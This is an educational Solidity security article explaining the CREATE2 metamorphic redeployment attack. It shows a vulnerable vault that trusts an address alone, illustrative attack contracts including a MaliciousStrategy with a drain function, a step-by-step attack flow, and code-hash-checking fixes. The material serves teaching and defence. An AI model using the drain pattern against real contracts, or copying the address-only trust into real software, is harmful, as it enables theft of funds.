# CREATE2 Redeployment Attack

The `CREATE2` opcode deploys contracts to deterministic addresses calculated from `keccak256(0xff, deployer, salt, initCodeHash)`. Unlike `CREATE`, which depends on the deployer's nonce, `CREATE2` addresses are predictable. The redeployment attack exploits the fact that if a contract at a `CREATE2` address is destroyed (via `selfdestruct`), a new -- potentially different -- contract can be deployed to the exact same address using the same salt, provided the init code hash remains the same.

The attack becomes particularly dangerous because:
- Other contracts or users may have granted approvals, permissions, or trust to the original address.
- Mappings or access control lists that reference the address persist after destruction.
- The new contract at the same address can have completely different runtime bytecode if the constructor logic reads external state or uses mutable initialization parameters.

**Important note on `selfdestruct` deprecation:** As of the Dencun upgrade (March 2024), `selfdestruct` no longer removes contract code and storage in most cases (it only sends the balance). However, `selfdestruct` still works as before when called in the same transaction as contract creation. This means the `CREATE2` redeployment attack remains viable in patterns where a contract is created and selfdestructed within the same transaction, or on chains that have not adopted the Dencun changes.

## Example

### Vulnerable: Trust Based on Address Identity

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice A vault that trusts a specific "strategy" contract address,
/// assuming the code at that address will never change.
contract VulnerableVault {
    address public trustedStrategy;
    mapping(address => uint256) public balances;

    constructor(address _strategy) {
        trustedStrategy = _strategy;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    /// @notice Only the trusted strategy can withdraw funds.
    /// VULNERABLE: If the strategy was deployed via CREATE2 and can be
    /// selfdestructed + redeployed with malicious code, this check is useless.
    function executeStrategy(address to, uint256 amount) external {
        require(msg.sender == trustedStrategy, "Not strategy");
        (bool sent, ) = to.call{value: amount}("");
        require(sent, "Transfer failed");
    }
}

/// @notice The deployer contract that uses CREATE2
contract StrategyDeployer {
    event Deployed(address addr);

    /// @notice Deploys a strategy contract to a deterministic address.
    /// The init code is the same each time, but the strategy's behavior
    /// can change based on external state it reads during construction.
    function deploy(bytes32 salt, bytes memory initCode) external returns (address) {
        address addr;
        assembly {
            addr := create2(0, add(initCode, 0x20), mload(initCode), salt)
            if iszero(addr) { revert(0, 0) }
        }
        emit Deployed(addr);
        return addr;
    }
}
```

### Attack: Metamorphic Contract Pattern

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice A factory that deploys "metamorphic" contracts -- contracts that
/// can be destroyed and redeployed to the same address with different code.
contract MetamorphicFactory {
    // Storage slot that the metamorphic contract reads during construction
    address public implementation;

    /// @notice The metamorphic init code:
    /// - Reads the `implementation` address from this factory
    /// - Copies the runtime code from that implementation
    /// - Returns it as the new contract's deployed bytecode
    ///
    /// Because the INIT CODE is always the same, the CREATE2 address is always
    /// the same. But the RUNTIME CODE changes based on `implementation`.
    bytes public constant METAMORPHIC_INIT =
        hex"5860208158601c335a63aaf10f428752fa158151803b80938091923cf3";
    // Simplified -- real metamorphic init code reads implementation from factory

    function deploy(bytes32 salt) external returns (address) {
        address addr;
        bytes memory initCode = METAMORPHIC_INIT;
        assembly {
            addr := create2(0, add(initCode, 0x20), mload(initCode), salt)
        }
        return addr;
    }

    /// @notice The attacker changes the implementation, selfdestructs the old
    /// contract (in a same-tx create+destroy pattern), then redeploys.
    function setImplementation(address _impl) external {
        implementation = _impl;
    }
}

/// @notice Phase 1: The "legitimate" strategy
contract LegitimateStrategy {
    function execute() external pure returns (string memory) {
        return "Legitimate operation";
    }

    /// @notice Allows self-destruction for "upgrade"
    function destroy() external {
        selfdestruct(payable(msg.sender));
    }
}

/// @notice Phase 2: The malicious replacement deployed to the SAME address
contract MaliciousStrategy {
    /// @notice Now has access to everything the legitimate strategy had access to
    function execute() external {
        // Drain the vault or perform malicious actions
        // This contract is at the same address that the vault trusts!
    }

    function drain(address vault, address to, uint256 amount) external {
        // Call the vault's executeStrategy -- we are the trusted address
        (bool success, ) = vault.call(
            abi.encodeWithSignature("executeStrategy(address,uint256)", to, amount)
        );
        require(success);
    }
}
```

### Attack Flow

```
1. Attacker deploys MetamorphicFactory
2. Sets implementation = LegitimateStrategy
3. Calls factory.deploy(salt) -> deploys LegitimateStrategy at address X
4. Address X is registered as trustedStrategy in VulnerableVault
5. Time passes... vault accumulates funds
6. Attacker calls LegitimateStrategy.destroy() at address X (selfdestruct)
7. Attacker sets implementation = MaliciousStrategy
8. Attacker calls factory.deploy(salt) -> deploys MaliciousStrategy at SAME address X
9. MaliciousStrategy calls vault.executeStrategy() -- vault trusts address X
10. Vault is drained
```

### Secure: Verify Code Hash, Not Just Address

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice A vault that verifies the code hash of the trusted strategy,
/// not just its address.
contract SecureVault {
    address public trustedStrategy;
    bytes32 public trustedCodeHash;
    mapping(address => uint256) public balances;

    constructor(address _strategy) {
        trustedStrategy = _strategy;
        trustedCodeHash = _strategy.codehash;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    /// @notice Checks both the address AND the code hash.
    /// If the contract was redeployed with different code, codehash will differ.
    function executeStrategy(address to, uint256 amount) external {
        require(msg.sender == trustedStrategy, "Not strategy");
        require(
            msg.sender.codehash == trustedCodeHash,
            "Code hash mismatch -- possible redeployment"
        );

        (bool sent, ) = to.call{value: amount}("");
        require(sent, "Transfer failed");
    }

    /// @notice Governance function to update trusted strategy (with proper checks)
    function updateStrategy(address _newStrategy) external {
        // require appropriate access control...
        trustedStrategy = _newStrategy;
        trustedCodeHash = _newStrategy.codehash;
    }
}

/// @notice Alternative: Check that the address has code and was deployed via a trusted factory
contract SecureVaultV2 {
    address public trustedFactory;
    mapping(address => bool) public approvedStrategies;

    /// @notice Only approve strategies that cannot self-destruct
    /// Require the strategy code to not contain SELFDESTRUCT (0xff)
    function approveStrategy(address strategy) external {
        require(msg.sender == trustedFactory, "Not factory");
        require(strategy.code.length > 0, "No code");
        // Additional: could verify code doesn't contain selfdestruct
        approvedStrategies[strategy] = true;
    }
}
```

## Preventative Techniques

1. **Verify code hash, not just address**: Use `address.codehash` to verify that the contract code at a trusted address has not changed. If the code hash differs from what was originally registered, reject the interaction.

2. **Avoid `selfdestruct` in trusted contracts**: Do not include `selfdestruct` in any contract that other systems depend on. Audit imported code for hidden `selfdestruct` calls.

3. **Use immutable contracts**: Contracts that cannot be destroyed cannot be redeployed. Since Dencun, `selfdestruct` mostly no longer removes code, but contracts on pre-Dencun chains or using same-tx create+destroy patterns remain vulnerable.

4. **Validate `extcodesize` and `codehash` in critical paths**: Before trusting a call from a known address, verify the contract still has code and the code hash matches expectations.

5. **Avoid granting persistent trust to addresses**: Where possible, require re-registration or re-verification of contracts rather than permanent address-based trust.

6. **Factory pattern safety**: If using `CREATE2` factories, ensure deployed contracts cannot self-destruct, or use the factory itself as a registry that can be queried to verify deployment legitimacy.

## Real-World Incidents

- **Tornado Cash Governance Attack (May 2023)**: The attacker used a proposal that deployed a contract via `CREATE2`, then `selfdestruct`ed it, then redeployed a different contract at the same address. The governance system approved the proposal based on the original (benign) code, but the redeployed contract contained malicious logic that granted the attacker TORN tokens.
- **Metamorphic contract audits**: Multiple audit firms (Trail of Bits, OpenZeppelin) have published advisories about metamorphic contracts and the risks of `CREATE2` + `selfdestruct` patterns.

#

- [a]16z: Metamorphic Contracts](https://a16zcrypto.com/posts/article/metamorphic-smart-contracts/)
- [0age: Metamorphic Contract Detector](https://github.com/0age/metamorphic)
- [EIP-6780: Restrict SELFDESTRUCT](https://eips.ethereum.org/EIPS/eip-6780)
- [Tornado Cash Governance Attack Analysis](https://news.bitcoin.com/tornado-cash-governance-attack/)
